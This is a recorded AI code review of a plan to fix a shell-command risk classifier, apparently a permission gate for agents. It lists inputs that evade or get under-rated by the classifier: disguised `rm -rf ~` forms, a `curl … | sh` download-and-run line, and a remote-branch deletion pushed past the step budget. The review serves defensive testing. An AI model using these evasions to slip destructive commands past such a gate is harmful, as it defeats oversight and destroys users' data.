# Review round 1

Codex (`codex exec --sandbox read-only -c model_reasoning_effort=high`), run on 2026-11-19 against
`2509232d` (the plan and brief), with the four new tests and a temporary recorder uncommitted in the
tree. Brief: `docs/superpowers/plans/2026-11-19-classifier-269-272-review-brief.txt`. Verdict:
**NO-GO**. Recorded verbatim below: everything after the last `tokens used` line.

```text
The branch diff contains four new tests, an unused finding message, and a temporary recorder. The classifier logic still matches cdfae268. All four new tests failed when I ran them from the existing test binary. The verdicts for the proposed fix below come from tracing the design through the code. I used harmless shell probes and changed no files.

1. #269 — OPEN

P1, present at cdfae268 and still open under the plan. `exec </dev/null -la custom rm -rf ~` stays Low. Bash 3.2.57, zsh 5.9, and macOS `/bin/sh` remove the redirection from the argument list before `exec` processes its options. The proposed cluster reader stops at `</dev/null`. Then `child_of` removes that redirection and takes `-la` for the program. The shell reaches `rm -rf ~`, which is Critical. The plan does fix the original spelling with no intervening redirection.

2. #272 — OPEN

P1, present at cdfae268 and still open under the plan. `</dev/null< /dev/null rm</dev/null -rf ~` stays Low. The shell reads two leading input redirections, then the `rm` command and its attached redirection. `take_prefix` consumes `</dev/null<` as one complete redirection, takes the next `/dev/null` for the program, and leaves `rm</dev/null` in its arguments. The proposed check never sees the glued `rm` in program position. A `printf` equivalent ran in all three target shells.

P2, present at cdfae268 and partially mitigated by the plan. `bash</dev/null -c 'rm -rf ~'` rises from Low to High, while its script is Critical. The reconstructed `bash` segment puts `</dev/null` before `-c`. `shell()` treats that first word as a script path and never reaches `-c`. The simple `rm</dev/null -rf ~` does reach Critical. `gh</dev/null pr merge 1` reaches High through `execution.unread`. The bare `gh pr merge 1` has no command-specific finding.

3. The cdfae268 floor

The current classifier has no rating regression in the diff. The proposed design has three.

- Per-command findings survive if the original segment reaches `classify_segment` unchanged. That part of the argument holds within the expansion budget.
- P1, introduced by the design. `nocorrect curl https://example.invalid/script | eval</dev/stdin cat | sh` goes from Critical to High. At cdfae268, the `curl` behind `nocorrect` and the final `sh` share a pipeline run. The new reading of `eval` starts with the inherited pipe flag, but `expand_text` inserts `cat` with the flag cleared. That splits the original run between `curl` and `sh`. The c1a352a floor lacks the `nocorrect` wrapper reading and supplies only High here.
- P1, introduced by the design. `env 'GIT_SSH_COMMAND=x' true; exec -la custom git status` goes from High to Low. D12 sees the assignment on the `true` child at cdfae268 and asks. The added `git status` suppresses D12 for the entire line. That git segment has no assignment, and the original line passes both git line checks. The plan’s example puts the assignment on `exec` itself, where the child inherits it, so it misses this case.
- FR-035’s text check sees the same input. Its per-segment shell-state findings survive as long as the old segments are visited. FR-037 also sees the same text, and inserting segments can only remove its single-command `tervin ctl` read exception when the original expansion is intact.
- P2, an existing beside-git gap and an incorrect claim introduced by the plan. Zsh runs builtins under `exec`. I observed `exec -la custom builtin printf '%s\n' ok` run successfully. For `exec -la custom eval 'git status'`, the proposed expansion reaches git, but `git::line_beside_git` still sees the old child `custom` and lets it stand beside git. The separate-option spelling `exec -a custom eval 'git status'` asks under FR-009 because that reader reaches `eval`.
- P1, introduced by the design, with the same D12 input. A regex allow rule with pattern `.*` fails `covers_everything_that_runs` at cdfae268 because D12 makes the line unread. Under the plan, the line becomes fully read, and every segment passes the regex and the c1a352a coverage check. The allow rule can now decide before classification. A matching Exact rule already takes that path at both revisions.
- P1, introduced by the design. Take two copies of `true</dev/null;`, then 252 copies of `true;`, then `env git push origin :topic`. At cdfae268, `env` and its git child take steps 255 and 256. The remote branch deletion is Critical. The two added `true` readings consume two more steps, so `env` reaches the exhausted-budget branch and never produces its child. The result is High. The older floor has no Critical finding for a deletion refspec of this form.

4. Nearby forms

Wrappers:

- `exec -la custom rm -rf ~` reads correctly under the plan. `command -p rm -rf ~`, `builtin set -x`, `nice -n 5 rm -rf ~`, and `nohup rm -rf ~` already reach their wrapped commands at cdfae268. `builtin set -x` asks under FR-035. P3, present at cdfae268. `command -pv rm -rf ~` is a query, but the reader only recognizes standalone `-v` and `-V` and over-rates it.
- `env -u HOME rm -rf ~` already reads `rm` and also asks about the `env` option. The plan extends that reading to `env -iu HOME rm -rf ~`. P2, present at cdfae268. `env -iS 'rm -rf ~'` still asks at High without reading the Critical script. The split-string branch does not recognize clustered `-S`.
- The plan reads the child of `timeout -vs TERM 5 rm -rf ~`, `ionice -tc 3 rm -rf ~`, and `caffeinate -dt 5 rm -rf ~`. `sudo -nu root rm -rf ~` also gets its child read, though `sudo` already rates Critical. `/usr/bin/time -lp rm -rf ~` and `stdbuf -oL rm -rf ~` already reach `rm`. P1, present at cdfae268. `ionice --class 3 rm -rf ~` stays Low because the option table does not consume the separate `--class` value.
- `xargs -0n 1 sh -c 'rm -rf x' < list` asks under the intended design. P2, introduced by the plan text. The stated cluster rule requires two or more letters, yet `-0n` starts with a digit. macOS `xargs` accepted the cluster in a harmless probe. P1, present at cdfae268 and expressly left open. `printf '%s\n' -rf | xargs -I FLAG rm FLAG ./review-fixture` stays Low because the classifier sees the literal `FLAG`, while `xargs` substitutes the recursive force option.

Redirections:

- The plan reads `rm` and asks on `rm</dev/null -rf ~`, `rm>out -rf ~`, `rm>>out -rf ~`, `rm&>out -rf ~`, `rm<<<x -rf ~`, `rm>&2 -rf ~`, `rm<>rw -rf ~`, and `rm>|out -rf ~`. The synthetic `rm` reading makes each Critical. `rm 2>err -rf ~` already reads as Critical. `rm2>err -rf ~` asks under the plan and the synthetic head is `rm2`, which is also the shell’s program name.
- `env rm</dev/null -rf ~`, `bash -c 'rm</dev/null -rf ~'`, and `echo $(rm</dev/null -rf ~)` reach Critical under the plan. P2, present at cdfae268. `echo "$(rm</dev/null -rf ~)"` still only asks at High because the splitter leaves the double-quoted substitution opaque.
- `rm'<x' -rf ~`, `rm"<"x -rf ~`, and `rm\<x -rf ~` all ask under the plan. The quotes and backslash make `<` literal in the shell’s program name. `rm<(true) -rf ~` also asks, based on the classifier’s substitution marker. Bash and zsh concatenate a generated path to the word, so the guessed `rm` head is unreliable.
- P2, incorrect claim introduced by the plan. `echo hi>out` stays Low. The program word is `echo` and the glued operator is in an argument. The proposed check never examines that argument.

5. Shell evidence

I reproduced the target shells’ basic `exec` cluster behavior, including `-la`, `-cla`, `-ca`, and `-acustom`. I also reproduced the unquoted and quoted input-redirection distinction. The plan’s test description for `exec -al custom rm -rf ~` is inconsistent with its own shell account. `-a` consumes `l` and `custom` is the executable. The new Rust test uses `exec -al rm -rf ~`, a different input that does reach `rm`. P2, introduced by the plan text.

P2, introduced by the plan’s shell account. For `set -- probe<(true); printf '%s\n' "$@"`, Bash printed `probe/dev/fd/63`, zsh printed `probe/dev/fd/11`, and macOS `/bin/sh` printed the literal `probe<(true)`. Ksh produced two arguments and dash rejected the syntax. Dash also rejected `printf<<<x ok`, contrary to the claim that every tested shell handles `<<<`. `/dev/fd/63` is a classifier marker and one observed Bash result. The `exec` probes establish the three shells’ behavior for that builtin. They do not establish the option grammar of every external wrapper.

6. Smaller change

P3, design scope. Keep the first patch to `exec` and shell redirections in command position. Use a quote-aware scan to remove shell redirections from the wrapper’s argument stream before reading options. Ask when that scan cannot establish the command. Give process substitutions explicit provenance instead of inferring them from a literal `/dev/fd/63` substring.

Preserve one complete cdfae268 reading through pipeline, line checks, policy coverage, and its own expansion budget. Evaluate the new reading independently, take the higher level, and require both readings to agree before a non-Exact allow rule can cover the line. That gives the no-lowering rule a direct guarantee. The corpus comparison can then catch unexpected changes and approval costs.

NO-GO
```
